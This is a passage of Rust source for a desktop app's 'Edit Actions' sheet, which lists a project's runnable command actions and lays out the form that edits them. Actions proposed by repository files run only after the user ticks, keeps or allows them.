//! Edit Actions: a sheet over the dimmed window with a project's actions on
//! the left, what its own files propose under them with a tick each, and
//! the chosen action's form on the right. A field is kept as it is left,
//! and says Saved; a choice is kept as it is made. Nothing runs from here:
//! what the project's files propose waits for a person's tick and Keep.
use super::super::{
    card::{self, Paint},
    glyphs::Style,
    icons::Icon,
    renderer::{Align, Mark},
    sidebar::Rect,
    look::{self as the, Kind, State},
    text_field::{TextField, visible},
    theme::{Rgb, Theme, scale},
};
use super::{Action, Told, icon_name};
use desktop::window::{Event, KeyKind, MouseKind, View, modifiers};
use std::collections::BTreeSet;
use std::fmt::Write as _;
use std::time::Instant;

const WIDE: f64 = 820.;
const HIGH: f64 = 600.;
const HEAD: f64 = 60.;
const ROW: f64 = 46.;
const FIELD: f64 = 30.;
const MARGIN: f64 = 24.;

const RETURN: u16 = 0x24;
const ENTER: u16 = 0x4c;
const ESCAPE: u16 = 0x35;
const TAB: u16 = 0x30;

/// What a menu of the form chooses.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Choice {
    Icon,
    Key,
    When,
    Kept,
}

/// A field of the form.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Field {
    Name,
    Command,
}

/// What is chosen in the list.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Chosen {
    Action(String),
    Proposal(String),
    New,
}

/// What a press can land on.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Spot {
    Close,
    Row(String),
    Proposal(String),
    Tick(String),
    New,
    Keep,
    Field(Field),
    Select(Choice),
    Opens,
    Allow,
    Deny,
    Remove,
    RemoveYes,
    RemoveNo,
    Add,
    Setup,
    Retry,
}

/// What the window does for the page.
pub enum Outcome {
    Stay,
    Close,
    /// Requests to its computer, one after another: the words after
    /// `projects actions ROOT`.
    Ask(Vec<Vec<String>>),
    /// A menu of choices under a control: each title, its value, whether it
    /// holds.
    Menu(Choice, Vec<(String, String, bool)>, Rect),
    /// The card of the project's setup.
    Setup,
}

pub struct Page {
    pub root: String,
    project: String,
    /// Its workspace that opened it, for the setup's card.
    pub workspace: String,
    told: Option<Told>,
    says: Option<String>,
    /// A request is on its way: what it changes shows once it is back.
    waiting: bool,
    chosen: Option<Chosen>,
    name: TextField,
    command: TextField,
    focus: Option<Field>,
    ticks: BTreeSet<String>,
    /// What was kept last, and when: it says Saved for a moment.
    saved: Option<(Spot, Instant)>,
    /// What the answer on its way keeps, and the name to choose by after
    /// an action was added or renamed.
    keeping: Option<Spot>,
    choose_name: Option<String>,
    pointer: Option<(f64, f64)>,
    held: Option<Spot>,
    /// Remove was pressed: the form asks before it goes.
    removing: bool,
    /// The repository's keys this sheet showed, told to its computer.
    seen: BTreeSet<String>,
}

/// The parts of the sheet, where they are.
struct Layout {
    sheet: Rect,
    list: Rect,
    spots: Vec<(Spot, Rect)>,
    /// Words, each with its place, style and ink.
    words: Vec<(String, Rect, Style, Ink)>,
    icons: Vec<(Icon, Rect, Ink)>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Ink {
    Label,
    Secondary,
    Tertiary,
    Blocked,
    /// A ticked box: filled, with a white check, as Ship's files are.
    Ticked,
}

impl Page {
    pub fn new(root: String, project: String, workspace: String, chosen: Option<String>) -> Page {
        Page {
            root,
            project,
            workspace,
            told: None,
            says: None,
            waiting: true,
            chosen: chosen.map(Chosen::Action),
            name: TextField::default(),
            command: TextField::default(),
            focus: None,
            ticks: BTreeSet::new(),
            saved: None,
            keeping: None,
            choose_name: None,
            pointer: None,
            held: None,
            removing: false,
            seen: BTreeSet::new(),
        }
    }

    /// What its computer answered: the list as it is now.
    pub fn told(&mut self, body: &str) {
        self.waiting = false;
        let Some(told) = Told::of(body) else {
            self.says = Some("Update Moonship on this computer to keep actions.".into());
            return;
        };
        self.says = None;
        if let Some(name) = self.choose_name.take()
            && let Some(action) = told.actions.list.iter().find(|a| a.name.eq_ignore_ascii_case(&name))
        {
            self.chosen = Some(Chosen::Action(action.id.clone()));
        }
        // Ticks of what is no longer proposed go.
        self.ticks.retain(|id| told.proposed.iter().any(|p| &p.id == id));
        let still = match &self.chosen {
            Some(Chosen::Action(id)) => told.actions.by_id(id).is_some(),
            Some(Chosen::Proposal(id)) => told.proposed.iter().any(|p| &p.id == id),
            Some(Chosen::New) => true,
            None => false,
        };
        if !still {
            // The first of its own; else the first the project proposes;
            // else its setup; else a new one.
            let own = told.actions.list.iter().find(|a| !a.setup()).map(|a| Chosen::Action(a.id.clone()));
            let proposed = told.proposed.first().map(|p| Chosen::Proposal(p.id.clone()));
            let setup = told.actions.list.first().map(|a| Chosen::Action(a.id.clone()));
            self.chosen = Some(own.or(proposed).or(setup).unwrap_or(Chosen::New));
        }
        if let Some(spot) = self.keeping.take() {
            self.saved = Some((spot, Instant::now()));
        }
        self.told = Some(told);
        self.fill();
    }

    /// Opened again, on the action of `id`.
    pub fn choose(&mut self, id: Option<String>) {
        if let Some(id) = id {
            self.removing = false;
            self.focus = None;
            self.chosen = Some(Chosen::Action(id));
            self.fill();
        }
    }

    /// A change its computer refused, with what it says now where it could
    /// be read again: a press on what the file no longer says shows what
    /// it says now.
    pub fn refused(&mut self, message: String, now: Option<&str>) {
        self.keeping = None;
        self.choose_name = None;
        if let Some(body) = now {
            self.told(body);
        }
        self.failed(message);
    }

    /// A repository's key the form shows that the person had not seen: it
    /// runs its action from now on, which its computer is told once.
    pub fn seeing(&mut self) -> Outcome {
        let Some(mark) = self.action().map(|a| a.unseen.clone()).filter(|mark| !mark.is_empty()) else { return Outcome::Stay };
        if !self.seen.insert(mark.clone()) {
            return Outcome::Stay;
        }
        Outcome::Ask(vec![vec!["seen".into(), mark]])
    }

    /// What the form says under the key of `action`, and in which ink:
    /// where an action of the person's own holds the same key, which one
    /// it runs, in the caution ink.
    fn key_says(&self, action: &Action) -> (String, Ink) {
        let Some(actions) = self.told.as_ref().map(|t| &t.actions).filter(|actions| actions.held(action)) else {
            return ("Runs it from anywhere in the window.".into(), Ink::Tertiary);
        };
        let key = key_words(action.key);
        let own = actions.list.iter().find(|a| a.own() && a.key == action.key).map(|a| a.name.trim()).filter(|name| !name.is_empty());
        let says = match own {
            Some(name) => format!("{key} runs your own action “{name}”, so it does not run this one."),
            None => format!("{key} runs an action of your own, so it does not run this one."),
        };
        (says, Ink::Blocked)
    }

    /// What went wrong, said where the form is.
    pub fn failed(&mut self, message: String) {
        self.waiting = false;
        self.keeping = None;
        self.choose_name = None;
        self.says = Some(message);
        self.fill();
    }

    fn action(&self) -> Option<&Action> {
        let Some(Chosen::Action(id)) = &self.chosen else { return None };
        self.told.as_ref()?.actions.by_id(id)
    }

    fn proposal(&self) -> Option<&Action> {
        let Some(Chosen::Proposal(id)) = &self.chosen else { return None };
        self.told.as_ref()?.proposed.iter().find(|p| &p.id == id)
    }

    /// The fields say what the chosen action is.
    fn fill(&mut self) {
        let (name, command) = match (self.action(), &self.chosen) {
            (Some(action), _) => (action.name.clone(), action.command.clone()),
            (None, Some(Chosen::New)) => (self.name.value.clone(), self.command.value.clone()),
            _ => (String::new(), String::new()),
        };
        if self.focus != Some(Field::Name) || self.name.value.is_empty() {
            self.name = TextField::new(name, false);
        }
        if self.focus != Some(Field::Command) || self.command.value.is_empty() {
            self.command = TextField::new(command, false);
        }
    }

    fn field(&mut self, field: Field) -> &mut TextField {
        match field {
            Field::Name => &mut self.name,
            Field::Command => &mut self.command,
        }
    }

    /// A field is left: what it says is kept, if it changed.
    fn leave(&mut self) -> Outcome {
        let Some(field) = self.focus.take() else { return Outcome::Stay };
        let Some(action) = self.action().cloned() else { return Outcome::Stay };
        if action.setup() {
            return Outcome::Stay;
        }
        let value = self.field(field).value.trim().to_owned();
        let (old, flag) = match field {
            Field::Name => (action.name.as_str(), "--name"),
            Field::Command => (action.command.as_str(), "--command"),
        };
        if value == old {
            return Outcome::Stay;
        }
        if value.is_empty() {
            self.fill();
            self.says = Some(if field == Field::Name { "An action needs a name." } else { "An action needs a command." }.into());
            return Outcome::Stay;
        }
        if field == Field::Name {
            self.choose_name = Some(value.clone());
        }
        self.ask(Spot::Field(field), vec![editing(&action, [flag.into(), value])])
    }

    fn ask(&mut self, spot: Spot, asks: Vec<Vec<String>>) -> Outcome {
        self.waiting = true;
        self.says = None;
        self.keeping = Some(spot);
        Outcome::Ask(asks)
    }

    /// The least key no other action has, for one that is added.
    fn free_key(&self, taken: &[u8]) -> Option<u8> {
        let list = self.told.as_ref().map(|t| &t.actions.list[..]).unwrap_or_default();
        (1..=9).find(|k| !list.iter().any(|a| a.key == *k) && !taken.contains(k))
    }

    /// The words that add an action as it is, with a key no other has.
    pub(crate) fn adding(action: &Action, key: Option<u8>) -> Vec<String> {
        let mut words = vec!["add".to_owned(), action.name.clone(), action.command.clone(), "--icon".into(), if action.icon.is_empty() { "play".into() } else { action.icon.clone() }];
        if let Some(key) = key {
            words.extend(["--key".to_owned(), key.to_string()]);
        }
        if action.opens {
            words.push("--opens".into());
        }
        if !action.when.is_empty() {
            words.extend(["--when".to_owned(), action.when.clone()]);
        }
        words
    }

    /// A value chosen from a control's menu.
    pub fn chosen(&mut self, choice: Choice, value: &str) -> Outcome {
        let Some(action) = self.action().cloned() else { return Outcome::Stay };
        let mut asks = vec![];
        let flag = match choice {
            Choice::Icon => "--icon",
            Choice::Key => {
                // A key another action has moves to this one.
                if let Ok(key) = value.parse::<u8>()
                    && key > 0
                {
                    let list = self.told.as_ref().map(|t| &t.actions.list[..]).unwrap_or_default();
                    for other in list.iter().filter(|a| takes(&action, a, key)) {
                        asks.push(editing(other, ["--key".into(), "0".into()]));
                    }
                }
                "--key"
            }
            Choice::When => "--when",
            Choice::Kept => {
                asks.push(editing(&action, [if value == "repository" { "--shared" } else { "--own" }.into()]));
                return self.ask(Spot::Select(choice), asks);
            }
        };
        asks.push(editing(&action, [flag.into(), value.into()]));
        self.ask(Spot::Select(choice), asks)
    }

    /// The menu of a control: its titles, values, and the one that holds.
    fn menu(&self, choice: Choice) -> Vec<(String, String, bool)> {
        let Some(action) = self.action() else { return vec![] };
        match choice {
            Choice::Icon => crate::projects::actions::ICONS.iter().map(|icon| (icon_name(icon).to_owned(), (*icon).to_owned(), action.icon == *icon)).collect(),
            Choice::Key => {
                let list = self.told.as_ref().map(|t| &t.actions.list[..]).unwrap_or_default();
                let mut items = vec![("None".to_owned(), "0".to_owned(), action.key == 0)];
                for key in 1..=9u8 {
                    let other = list.iter().find(|a| takes(action, a, key));
                    let title = match other {
                        Some(other) => format!("{} · now {}", key_words(key), other.name),
                        None => key_words(key),
                    };
                    items.push((title, key.to_string(), action.key == key));
                }
                items
            }
            Choice::When => WHEN.iter().map(|(word, title, _)| ((*title).to_owned(), if word.is_empty() { "never".to_owned() } else { (*word).to_owned() }, action.when == *word)).collect(),
            Choice::Kept => vec![
                ("On This Computer".to_owned(), "own".to_owned(), !action.shared()),
                ("In the Repository".to_owned(), "repository".to_owned(), action.shared()),
            ],
        }
    }

    pub fn input(&mut self, view: View, event: &Event, size: (usize, usize), scale: f64) -> Outcome {
        view.request_frame();
        let layout = self.lay_out(size, scale);
        match event {
            Event::Key(key) if key.kind == Some(KeyKind::Down) => {
                match key.code {
                    ESCAPE if self.focus.is_some() => {
                        self.focus = None;
                        self.fill();
                        return Outcome::Stay;
                    }
                    ESCAPE if self.removing => {
                        self.removing = false;
                        return Outcome::Stay;
                    }
                    ESCAPE => return Outcome::Close,
                    RETURN | ENTER if self.focus.is_some() => {
                        return if self.chosen == Some(Chosen::New) { self.add() } else { self.leave() };
                    }
                    TAB if self.focus.is_some() => {
                        let next = if self.focus == Some(Field::Name) { Field::Command } else { Field::Name };
                        let outcome = if self.chosen == Some(Chosen::New) { Outcome::Stay } else { self.leave() };
                        self.focus = Some(next);
                        self.field(next).select_all();
                        return outcome;
                    }
                    _ => {}
                }
                if let Some(field) = self.focus
                    && self.editable()
                {
                    self.field(field).edit_key(view, key);
                }
                Outcome::Stay
            }
            Event::Text(text) | Event::Paste(text) => {
                if let Some(field) = self.focus
                    && self.editable()
                {
                    let field = self.field(field);
                    field.clear_composing();
                    // A command pasted on several lines stays one line here:
                    // its shell takes it as written.
                    field.insert(text, matches!(event, Event::Paste(_)));
                }
                Outcome::Stay
            }
            Event::Marked { text, selected } => {
                if let Some(field) = self.focus {
                    let field = self.field(field);
                    field.composing.clone_from(text);
                    field.composing_cursor = *selected;
                }
                Outcome::Stay
            }
            Event::Copy => {
                if let Some(field) = self.focus
                    && let Some(text) = self.field(field).selected_text().map(str::to_owned)
                {
                    let _ = view.set_pasteboard_text(&text);
                }
                Outcome::Stay
            }
            Event::Left => {
                self.pointer = None;
                Outcome::Stay
            }
            Event::Mouse(mouse) => self.mouse(mouse, &layout, scale),
            _ => Outcome::Stay,
        }
    }

    /// Whether the fields take what is typed: an action of the person's or
    /// of the repository, or a new one; not the setup, nor a proposal.
    fn editable(&self) -> bool {
        match &self.chosen {
            Some(Chosen::New) => true,
            Some(Chosen::Action(_)) => self.action().is_some_and(|a| !a.setup()),
            _ => false,
        }
    }

    pub fn select_all(&mut self) {
        if let Some(field) = self.focus {
            self.field(field).select_all();
        }
    }

    fn mouse(&mut self, mouse: &desktop::window::Mouse, layout: &Layout, scale: f64) -> Outcome {
        self.pointer = Some((mouse.x, mouse.y));
        let spot = layout.spots.iter().rev().find(|(_, r)| r.contains(mouse.x, mouse.y)).map(|(spot, _)| spot.clone());
        match mouse.kind {
            MouseKind::Down if mouse.button == 0 => {
                if !layout.sheet.contains(mouse.x, mouse.y) {
                    let left = self.leave();
                    return if matches!(left, Outcome::Stay) { Outcome::Close } else { left };
                }
                if let Some(Spot::Field(field)) = spot {
                    let left = if self.focus != Some(field) && self.chosen != Some(Chosen::New) { self.leave() } else { Outcome::Stay };
                    if !self.editable() {
                        return left;
                    }
                    self.focus = Some(field);
                    let r = layout.spots.iter().find(|(s, _)| *s == Spot::Field(field)).map(|(_, r)| *r).unwrap_or_default();
                    let inner = Rect { x: r.x + px(10., scale), width: r.width - px(20., scale), ..r };
                    let extend = mouse.modifiers & modifiers::SHIFT != 0;
                    let text = self.field(field);
                    text.locate_in(face(field), mouse.x, inner, scale, extend, mouse.clicks);
                    text.dragging = true;
                    return left;
                }
                // A menu opens on the press, as everywhere.
                if let Some(Spot::Select(choice)) = spot {
                    let left = self.leave();
                    if !matches!(left, Outcome::Stay) {
                        return left;
                    }
                    let r = layout.spots.iter().find(|(s, _)| *s == Spot::Select(choice)).map(|(_, r)| *r).unwrap_or_default();
                    return Outcome::Menu(choice, self.menu(choice), r);
                }
                self.held = spot;
                Outcome::Stay
            }
            MouseKind::Dragged => {
                if let Some(field) = self.focus
                    && let Some(r) = layout.spots.iter().find(|(s, _)| *s == Spot::Field(field)).map(|(_, r)| *r)
                {
                    let inner = Rect { x: r.x + px(10., scale), width: r.width - px(20., scale), ..r };
                    let text = self.field(field);
                    if text.dragging {
                        text.locate_in(face(field), mouse.x, inner, scale, true, 1);
                    }
                }
                Outcome::Stay
            }
            MouseKind::Up => {
                if let Some(field) = self.focus {
                    self.field(field).dragging = false;
                }
                let Some(held) = self.held.take() else { return Outcome::Stay };
                if spot.as_ref() != Some(&held) || mouse.clicks > 1 {
                    return Outcome::Stay;
                }
                self.press(held)
            }
            _ => Outcome::Stay,
        }
    }

    fn press(&mut self, spot: Spot) -> Outcome {
        let left = self.leave();
        if !matches!(left, Outcome::Stay) {
            return left;
        }
        match spot {
            Spot::Close => Outcome::Close,
            Spot::Row(id) => {
                self.removing = false;
                self.chosen = Some(Chosen::Action(id));
                self.says = None;
                self.fill();
                Outcome::Stay
            }
            Spot::Proposal(id) => {
                self.removing = false;
                self.chosen = Some(Chosen::Proposal(id));
                self.says = None;
                self.fill();
                Outcome::Stay
            }
            Spot::Tick(id) => {
                if !self.ticks.remove(&id) {
                    self.ticks.insert(id);
                }
                Outcome::Stay
            }
            Spot::New => {
                self.removing = false;
                self.chosen = Some(Chosen::New);
                self.name = TextField::default();
                self.command = TextField::default();
                self.focus = Some(Field::Name);
                self.says = None;
                Outcome::Stay
            }
            Spot::Keep => {
                let Some(told) = &self.told else { return Outcome::Stay };
                let ticked: Vec<Action> = told.proposed.iter().filter(|p| self.ticks.contains(&p.id)).cloned().collect();
                let mut taken = vec![];
                let mut asks = vec![];
                for action in &ticked {
                    let key = self.free_key(&taken);
                    taken.extend(key);
                    asks.push(Self::adding(action, key));
                }
                if asks.is_empty() {
                    return Outcome::Stay;
                }
                self.ticks.clear();
                self.choose_name = ticked.first().map(|a| a.name.clone());
                self.ask(Spot::Keep, asks)
            }
            Spot::Add => self.add(),
            Spot::Opens => {
                let Some(action) = self.action() else { return Outcome::Stay };
                let words = editing(action, [if action.opens { "--no-opens" } else { "--opens" }.into()]);
                self.ask(Spot::Opens, vec![words])
            }
            Spot::Allow | Spot::Deny => {
                let Some(action) = self.action() else { return Outcome::Stay };
                // Allow says what the sheet shows: what the file says
                // otherwise since is not allowed.
                let mut words = vec![if spot == Spot::Allow { "allow" } else { "deny" }.to_owned(), action.id.clone()];
                if spot == Spot::Allow && !action.hash.is_empty() {
                    words.extend(["--shown".to_owned(), action.hash.clone()]);
                }
                self.ask(Spot::Select(Choice::When), vec![words])
            }
            Spot::Remove => {
                self.removing = true;
                Outcome::Stay
            }
            Spot::RemoveNo => {
                self.removing = false;
                Outcome::Stay
            }
            Spot::RemoveYes => {
                self.removing = false;
                let Some(action) = self.action() else { return Outcome::Stay };
                let words = vec!["remove".into(), action.id.clone()];
                self.chosen = None;
                self.ask(Spot::Remove, vec![words])
            }
            Spot::Setup => Outcome::Setup,
            Spot::Retry => self.ask(Spot::Retry, vec![vec![]]),
            Spot::Field(_) | Spot::Select(_) => Outcome::Stay,
        }
    }

    /// The new action, or the proposal chosen, is kept.
    fn add(&mut self) -> Outcome {
        if let Some(proposal) = self.proposal().cloned() {
            let key = self.free_key(&[]);
            self.choose_name = Some(proposal.name.clone());
            return self.ask(Spot::Keep, vec![Self::adding(&proposal, key)]);
        }
        let (name, command) = (self.name.value.trim().to_owned(), self.command.value.trim().to_owned());
        if name.is_empty() || command.is_empty() {
            self.says = Some(if name.is_empty() { "Give it a name: what the button says." } else { "Give it a command: what it runs." }.into());
            self.focus = Some(if name.is_empty() { Field::Name } else { Field::Command });
            return Outcome::Stay;
        }
        let (icon, opens) = crate::projects::actions::icon_of(&name);
        let action = Action { name: name.clone(), command, icon: icon.to_owned(), opens, ..Action::default() };
        let key = self.free_key(&[]);
        self.focus = None;
        self.choose_name = Some(name);
        self.ask(Spot::Add, vec![Self::adding(&action, key)])
    }

    fn lay_out(&self, (width, height): (usize, usize), scale: f64) -> Layout {
        let p = |n: f64| px(n, scale);
        let (w, h) = (width as i32, height as i32);
        let sheet_w = p(WIDE).min(w - p(32.)).max(p(320.).min(w));
        let sheet_h = p(HIGH).min(h - p(32.)).max(p(300.).min(h));
        let sheet = Rect { x: (w - sheet_w) / 2, y: (h - sheet_h) / 2, width: sheet_w, height: sheet_h };
        let mut l = Layout { sheet, list: Rect::default(), spots: vec![], words: vec![], icons: vec![] };
        // The head: its title, the project, and the cross.
        let head = Rect { x: sheet.x + p(MARGIN), y: sheet.y + p(14.), width: sheet.width - p(2. * MARGIN + 30.), height: p(22.) };
        l.words.push(("Actions".into(), head, Style::Dialog, Ink::Label));
        let wide_title = (Style::Dialog.wide("Actions") * scale).ceil() as i32 + p(10.);
        l.words.push((self.project.clone(), Rect { x: head.x + wide_title, width: head.width - wide_title, ..head }, Style::Task, Ink::Secondary));
        // Its close, as Settings has it: Esc in a cap.
        let close_w = super::super::look::close_wide(scale);
        l.spots.push((Spot::Close, Rect { x: sheet.x + sheet.width - p(MARGIN - 4.) - close_w, y: sheet.y + p(13.), width: close_w, height: p(24.) }));
        let mut top = sheet.y + p(HEAD);
        // The repository's file that cannot be read, said across the sheet.
        if let Some(told) = self.told.as_ref().filter(|t| t.broken) {
            let file = if told.file.is_empty() { ".moonship/actions.json" } else { told.file.as_str() };
            let line = Rect { x: sheet.x + p(MARGIN), y: top - p(14.), width: sheet.width - p(2. * MARGIN), height: p(16.) };
            l.words.push((format!("{file} cannot be read: its actions are left out, and nothing is written over it."), line, Style::Note, Ink::Blocked));
            top += p(14.);
        }
        let list_w = (sheet.width * 34 / 100).clamp(p(180.), p(280.));
        let list = Rect { x: sheet.x + p(12.), y: top, width: list_w - p(12.), height: sheet.y + sheet.height - top - p(12.) };
        l.list = list;
        let mut y = list.y;
        let row = p(ROW);
        if let Some(told) = &self.told {
            for action in &told.actions.list {
                let r = Rect { x: list.x, y, width: list.width, height: row };
                l.spots.push((Spot::Row(action.id.clone()), r));
                l.icons.push((action.glyph(), Rect { x: r.x + p(10.), y: r.y, width: p(18.), height: row }, Ink::Secondary));
                let x = r.x + p(36.);
                let room = r.x + r.width - p(8.) - x;
                l.words.push((action.name.clone(), Rect { x, y: r.y + p(6.), width: room, height: p(18.) }, Style::Message, Ink::Label));
                let mut second = first_line(&action.command);
                let where_ = match action.source.as_str() {
                    "setup" => " · setup",
                    "repository" => " · repository",
                    _ => "",
                };
                second.push_str(where_);
                l.words.push((second, Rect { x, y: r.y + p(24.), width: room, height: p(16.) }, Style::Note, Ink::Tertiary));
                y += row;
            }
            let r = Rect { x: list.x, y, width: list.width, height: p(34.) };
            l.spots.push((Spot::New, r));
            l.icons.push((Icon::Plus, Rect { x: r.x + p(10.), width: p(18.), ..r }, Ink::Secondary));
            l.words.push(("New Action".into(), Rect { x: r.x + p(36.), width: r.width - p(44.), ..r }, Style::Message, Ink::Secondary));
            y += p(34.);
            if !told.proposed.is_empty() {
                y += p(12.);
                l.words.push(("Found in the project".into(), Rect { x: list.x + p(10.), y, width: list.width - p(10.), height: p(14.) }, Style::Caption, Ink::Tertiary));
                y += p(18.);
                let keep_h = if self.ticks.is_empty() { 0 } else { p(40.) };
                let bottom = list.y + list.height - keep_h;
                for proposal in &told.proposed {
                    if y + row > bottom {
                        break;
                    }
                    let r = Rect { x: list.x, y, width: list.width, height: row };
                    l.spots.push((Spot::Proposal(proposal.id.clone()), r));
                    let tick = Rect { x: r.x + p(6.), y: r.y + p(11.), width: p(24.), height: p(24.) };
                    l.spots.push((Spot::Tick(proposal.id.clone()), tick));
                    let on = self.ticks.contains(&proposal.id);
                    l.icons.push((if on { Icon::Check } else { Icon::Unchecked }, tick, if on { Ink::Ticked } else { Ink::Secondary }));
                    let x = r.x + p(36.);
                    let room = r.x + r.width - p(8.) - x;
                    l.words.push((proposal.name.clone(), Rect { x, y: r.y + p(6.), width: room, height: p(18.) }, Style::Message, Ink::Label));
                    l.words.push((format!("{} · {}", first_line(&proposal.command), proposal.from), Rect { x, y: r.y + p(24.), width: room, height: p(16.) }, Style::Note, Ink::Tertiary));
                    y += row;
                }
                if !self.ticks.is_empty() {
                    let r = Rect { x: list.x + p(6.), y: list.y + list.height - p(32.), width: list.width - p(12.), height: p(30.) };
                    l.spots.push((Spot::Keep, r));
                }
            }
        }
        // The form.
        let x = list.x + list.width + p(MARGIN);
        let detail = Rect { x, y: top, width: sheet.x + sheet.width - p(MARGIN) - x, height: list.height };
        self.lay_out_form(&mut l, detail, scale);
        l
    }

    fn lay_out_form(&self, l: &mut Layout, r: Rect, scale: f64) {
        let p = |n: f64| px(n, scale);
        let mut y = r.y;
        // A field's label: a word as it is written, in the secondary ink,
        // at the size of Settings' group headings. Nothing is in capitals
        // but a key cap.
        let caption = |l: &mut Layout, y: &mut i32, x: i32, width: i32, words: &str| {
            l.words.push((words.to_owned(), Rect { x, y: *y, width, height: p(14.) }, Style::Caption, Ink::Secondary));
            *y += p(18.);
        };
        // A note under its control: on a second line where one is too
        // narrow for it, never cut.
        let note = |l: &mut Layout, y: &mut i32, x: i32, width: i32, words: &str, ink: Ink| {
            let fits = |w: &str| (Style::Note.wide(w) * scale).ceil() as i32 <= width;
            let split = (!fits(words)).then(|| words.match_indices(' ').map(|(at, _)| at).rev().find(|&at| fits(&words[..at]))).flatten();
            match split {
                Some(at) => {
                    l.words.push((words[..at].to_owned(), Rect { x, y: *y + p(3.), width, height: p(16.) }, Style::Note, ink));
                    l.words.push((words[at + 1..].to_owned(), Rect { x, y: *y + p(19.), width, height: p(16.) }, Style::Note, ink));
                    *y += p(42.);
                }
                None => {
                    l.words.push((words.to_owned(), Rect { x, y: *y + p(3.), width, height: p(16.) }, Style::Note, ink));
                    *y += p(26.);
                }
            }
        };
        if self.told.is_none() {
            let words = if self.waiting { "Reading the project’s actions…" } else { "" };
            l.words.push((words.into(), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Message, Ink::Secondary));
            if let Some(says) = &self.says {
                l.words.push((says.clone(), Rect { x: r.x, y: y + p(24.), width: r.width, height: p(18.) }, Style::Note, Ink::Blocked));
                l.spots.push((Spot::Retry, Rect { x: r.x, y: y + p(50.), width: p(90.), height: p(28.) }));
            }
            return;
        }
        if let Some(says) = &self.says {
            l.words.push((says.clone(), Rect { x: r.x, y: r.y + r.height - p(18.), width: r.width, height: p(16.) }, Style::Note, Ink::Blocked));
        }
        // A proposal: what it would be, and Keep.
        if let Some(proposal) = self.proposal() {
            l.icons.push((proposal.glyph(), Rect { x: r.x, y, width: p(20.), height: p(24.) }, Ink::Label));
            l.words.push((proposal.name.clone(), Rect { x: r.x + p(30.), y, width: r.width - p(30.), height: p(24.) }, Style::Dialog, Ink::Label));
            y += p(34.);
            l.words.push((format!("Found in {}. Nothing runs until you keep it, and then only when you press it{}.", proposal.from, when_words(&proposal.when)), Rect { x: r.x, y, width: r.width, height: p(16.) }, Style::Note, Ink::Secondary));
            y += p(30.);
            caption(l, &mut y, r.x, r.width, "Command");
            l.words.push((first_line(&proposal.command), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Mono, Ink::Label));
            y += p(36.);
            l.spots.push((Spot::Add, Rect { x: r.x, y, width: p(140.), height: p(30.) }));
            return;
        }
        // A new action: its name and command, and Add.
        if self.chosen == Some(Chosen::New) {
            l.words.push(("New Action".into(), Rect { x: r.x, y, width: r.width, height: p(24.) }, Style::Dialog, Ink::Label));
            y += p(40.);
            for (field, title, words) in [(Field::Name, "Name", NAME_SAYS), (Field::Command, "Command", COMMAND_SAYS)] {
                caption(l, &mut y, r.x, r.width, title);
                l.spots.push((Spot::Field(field), Rect { x: r.x, y, width: r.width, height: p(FIELD) }));
                y += p(FIELD);
                note(l, &mut y, r.x, r.width, words, Ink::Tertiary);
            }
            y += p(6.);
            l.spots.push((Spot::Add, Rect { x: r.x, y, width: p(120.), height: p(30.) }));
            return;
        }
        let Some(action) = self.action() else {
            let words = if self.told.as_ref().is_some_and(|t| t.proposed.is_empty()) { "This project has no actions yet: New Action adds one." } else { "Tick what this project runs, then Keep." };
            l.words.push((words.into(), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Message, Ink::Secondary));
            return;
        };
        // Its icon and name, and where it is kept.
        l.icons.push((action.glyph(), Rect { x: r.x, y, width: p(20.), height: p(24.) }, Ink::Label));
        l.words.push((action.name.clone(), Rect { x: r.x + p(30.), y, width: r.width - p(30.), height: p(24.) }, Style::Dialog, Ink::Label));
        y += p(40.);
        if action.setup() {
            caption(l, &mut y, r.x, r.width, "Command");
            l.words.push((first_line(&action.command), Rect { x: r.x, y, width: r.width, height: p(20.) }, Style::Mono, Ink::Label));
            y += p(28.);
            let on = if action.on { "Runs in each new workspace before its agent starts." } else { "Is off: new workspaces start without it." };
            l.words.push((on.into(), Rect { x: r.x, y, width: r.width, height: p(16.) }, Style::Note, Ink::Secondary));
            y += p(30.);
            l.spots.push((Spot::Setup, Rect { x: r.x, y, width: p(130.), height: p(30.) }));
            return;
        }
        for (field, title, words) in [(Field::Name, "Name", NAME_SAYS), (Field::Command, "Command", COMMAND_SAYS)] {
            caption(l, &mut y, r.x, r.width, title);
            l.spots.push((Spot::Field(field), Rect { x: r.x, y, width: r.width, height: p(FIELD) }));
            y += p(FIELD);
            note(l, &mut y, r.x, r.width, words, Ink::Tertiary);
        }
        // Two choices to a row.
        let half = (r.width - p(16.)) / 2;
        let (key_says, key_ink) = self.key_says(action);
        for pair in [[(Choice::Icon, "Icon", "The mark beside its name.", Ink::Tertiary), (Choice::Key, "Key", key_says.as_str(), key_ink)], [(Choice::When, "Runs", WHEN_SAYS, Ink::Tertiary), (Choice::Kept, "Kept", KEPT_SAYS, Ink::Tertiary)]] {
            let mut bottom = y;
            for (at, (choice, title, words, ink)) in pair.into_iter().enumerate() {
                let x = r.x + at as i32 * (half + p(16.));
                let mut yy = y;
                caption(l, &mut yy, x, half, title);
                l.spots.push((Spot::Select(choice), Rect { x, y: yy, width: half, height: p(FIELD) }));
                yy += p(FIELD);
                note(l, &mut yy, x, half, words, ink);
                bottom = bottom.max(yy);
            }
            y = bottom;
        }
        // A moment the repository asks for waits for the person's yes.
        if action.shared() && !action.when.is_empty() {
            let (words, spot) = if action.on { ("You allowed it to run by itself.", Spot::Deny) } else { ("From the repository: it runs by itself only once you allow it.", Spot::Allow) };
            l.words.push((words.into(), Rect { x: r.x, y, width: r.width - p(140.), height: p(28.) }, Style::Note, if action.on { Ink::Secondary } else { Ink::Blocked }));
            l.spots.push((spot, Rect { x: r.x + r.width - p(130.), y, width: p(130.), height: p(28.) }));
            y += p(38.);
        }
        let opens = Rect { x: r.x, y, width: r.width, height: p(24.) };
        l.spots.push((Spot::Opens, opens));
        l.icons.push((if action.opens { Icon::Check } else { Icon::Unchecked }, Rect { x: r.x, width: p(20.), ..opens }, if action.opens { Ink::Ticked } else { Ink::Secondary }));
        l.words.push(("Open its address in the browser when it is up".into(), Rect { x: r.x + p(28.), width: r.width - p(28.), ..opens }, Style::Message, Ink::Label));
        y += p(24.);
